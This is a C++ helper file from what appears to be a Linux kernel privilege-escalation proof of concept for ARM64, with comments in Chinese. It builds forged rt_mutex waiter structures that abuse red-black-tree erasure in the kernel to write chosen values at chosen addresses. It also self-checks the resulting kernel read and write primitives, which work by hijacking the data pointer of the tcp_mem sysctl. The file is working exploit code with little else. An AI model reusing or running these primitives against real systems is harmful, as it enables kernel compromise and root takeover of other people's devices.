#include "tools.h"
#include <chrono>
#include <cstring>
#include <thread>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <fstream>
#include <sstream>
#include "const.h"
#include "prim/prim.h"
#include "sys/syscall.h"
using std::cout, std::dec, std::endl, std::hex;
unsigned long rdcntfrq() {
    unsigned long v;
    asm volatile("mrs %0, cntfrq_el0" : "=r"(v));
    return v;
}

unsigned long rdcnt() {
    unsigned long v;
    asm volatile("mrs %0, cntvct_el0" : "=r"(v));
    return v;
}

void pstr(const char *s) {
    write(1, s, strlen(s));
}

long my_tid() {
    return syscall(__NR_gettid);
}

void mysleep(int ms) {
    std::this_thread::sleep_for(std::chrono::milliseconds(ms));
}

bool poc_verbose() {
    // 缓存环境变量避免原语热路径重复查找，仅控制调试细节输出。
    static const bool enabled = [] {
        const char *v = getenv("XYAO_VERBOSE");
        if (!v || !*v) v = getenv("VERBOSE");
        return v && *v && strcmp(v, "0") != 0;
    }();
    return enabled;
}

void ptime() {
    struct stat sb{};
    if (stat("/proc/self/exe", &sb) != 0) return;
    // 用时间戳加 8 小时再走 gmtime_r，避免 localtime_r 叠加 +8 导致小时溢出（如 27:01）。
    time_t utc8 = sb.st_mtime + 8 * 3600;
    tm t{};
    if (!gmtime_r(&utc8, &t)) return;
    printf("[启动] 二进制构建时间: %04d-%02d-%02d %02d:%02d:%02d (UTC+8)\n",
           t.tm_year + 1900, t.tm_mon + 1, t.tm_mday,
           t.tm_hour, t.tm_min, t.tm_sec);
}

void selfCheck() {
    Print print("自检");
    Prim::getInstance().write_rt(LINK_TCPMEM_DATA + slide, LINK_SYSCTL_TCP_MEM + slide, 0);//触发0号寄生写
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(LINK_SYSCTL_TCP_MEM + slide, data, 2, 1);//触发1号寄生写
    if (data.size() != 2) {
        print.err("读原语返回长度异常: size=", data.size(), " (期望 2)");
        exit(1);
    }
    //寄生写期望值
    unsigned long d0 = (LINK_TCPMEM_DATA + slide - 8) | 1;
    unsigned long d1 = LINK_TCPMEM_DATA + slide;
    if (data[0] == d0) print("0号布局自校验通过 (val=", ultohex(data[0], true), ")");
    else {
        print.err("0号布局自校验失败: 实际=", ultohex(data[0], true), " 期望=", ultohex(d0, true));
        exit(1);
    }
    if (data[1] == d1) print("1号布局自校验通过 (val=", ultohex(data[1], true), ")");
    else {
        print.err("1号布局自校验失败: 实际=", ultohex(data[1], true), " 期望=", ultohex(d1, true));
        exit(1);
    }
    Prim::getInstance().write_rt(LINK_SYSCTL_TCP_MEM + slide, 0, 2);//触发2号写原语
    Prim::getInstance().read_rt(LINK_SYSCTL_TCP_MEM + slide, data, 2, 1);//内部实现：上次读过该地址+布局相同。不再触发写原语
    if (data[0] == 0) print("2号布局自校验通过 (val=0x0)");
    else {
        print.err("2号布局自校验失败: 实际=", ultohex(data[0], true), " 期望=0x0");
        exit(1);
    }
}

void update_waiter_layout() {
    // *VICTIM = PAYLOAD, *PAYLOAD = (VICTIM - 8) | 1
    waiter_layout[0] = {
        (VICTIM - 8) | 1,        // tree_entry.__rb_parent_color
        PAYLOAD,   // rb_right
        0,         // rb_left = 0 ⇒ __rb_erase_augmented 的「Case 1: !tmp」分支
        0, 0, 0,   // pi_tree_entry（未用）
        INIT_TASK, // task（init_task，state=0 ⇒ wake_up_process 早退）
        LOCK,      // lock → 伪 rt_mutex
        0,          // @0x40/@0x44 vendor 字段（major/flags，实测 0x58 布局）
        130,       // prio（@0x48）
        0          // deadline（@0x50）
    };
    // *VICTIM = PAYLOAD, *(PAYLOAD + 8) = VICTIM
    waiter_layout[1] = {
        PAYLOAD,
        0,
        VICTIM,
        0, 0, 0,
        INIT_TASK,
        LOCK,
        0, 130, 0
    };
    // *VICTIM = 0
    waiter_layout[2] = {
        VICTIM - 8,
        0,
        0,
        0, 0, 0,
        INIT_TASK,
        LOCK,
        0, 130, 0
    };
    // 诊断用：把 task/lock 填成野指针。伪 waiter 一旦被内核消费，必然 oops，
    // 用来确认「涂栈是否真的落在 waiter 上」（与 slide 无关）。
    if (getenv("POISON")) {
        for (auto &l: waiter_layout) {
            l[6] = 0xdeadbeefdeadbeefUL;
            l[7] = 0xdeadbeefdeadbeefUL;
        }
    }
}

std::string ultohex(unsigned long v, bool showbase) {
    std::ostringstream os;
    if (showbase) os << "0x";
    os << std::hex << v << dec;
    return os.str();
}

unsigned long read_1_rt(unsigned long addr) {
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(addr, data, 1, 1);
    return data[0];
}

void write_1_rt(unsigned long addr, unsigned long val) {
    Prim::getInstance().write_rt(addr, val, 1);
}

std::vector<unsigned long> get_api(unsigned long n) {
    //警告：内存不一定够用，n别设太大了
    using std::string, std::vector;
    Print print("内核读");
    string path = "/proc/sys/net/ipv4/tcp_mem";
    std::ifstream ifs(path);
    vector<unsigned long> v;
    v.reserve(n);
    for (unsigned long i = 0; i < n; ++i) {
        string buf;
        if (std::getline(ifs, buf, '\t')) {
            v.push_back(stoul(buf));
        }
        else {
            print.err("读取 ", path, " 第 ", i, "/", n, " 项失败: ", strerror(errno));
            exit(1);
        }
    }
    if (v.empty()) {
        print.err(path, " 返回数据为空");
        exit(1);
    }
    else return v;
}